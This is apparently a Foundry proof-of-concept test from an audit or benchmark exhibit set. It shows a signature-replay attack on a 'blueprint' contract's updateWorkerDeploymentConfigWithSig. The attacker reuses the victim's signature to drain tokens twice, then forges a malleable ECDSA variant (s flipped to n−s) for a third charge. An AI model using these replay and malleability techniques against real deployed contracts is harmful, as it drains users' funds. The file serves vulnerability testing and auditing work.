// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L10_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant SECP256K1_N =
        0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    address private victim;
    address private attacker;
    bytes32 private projectId;
    bytes32 private requestID;
    string private updatedConfig;
    bytes private sig;
    uint256 private initialBal;

    function _setup() private {
        uint256 victimPk = 0xB0B;
        victim = vm.addr(victimPk);
        attacker = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, 1000e18);
        initialBal = mockToken.balanceOf(victim);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        projectId = bytes32(uint256(1));
        updatedConfig = "updated-config";

        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            workerAddress,
            "server",
            address(mockToken)
        );

        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId,
            updatedConfig,
            "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _tryMalleable() private {
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }

        bytes32 s2 = bytes32(SECP256K1_N - uint256(s));
        uint8 v2 = v == 27 ? 28 : 27;
        bytes memory sig2 = abi.encodePacked(r, s2, v2);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken),
                projectId,
                requestID,
                updatedConfig,
                sig2
            )
        );

        if (ok) {
            assertEq(
                mockToken.balanceOf(victim),
                initialBal - 3 * COST,
                "malleable replay did not drain victim"
            );
        }
    }

    function exploit() internal override {
        _setup();

        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            updatedConfig,
            sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            updatedConfig,
            sig
        );
        vm.stopPrank();

        assertEq(
            mockToken.balanceOf(victim),
            initialBal - 2 * COST,
            "signature replay did not drain victim"
        );

        _tryMalleable();
    }
}
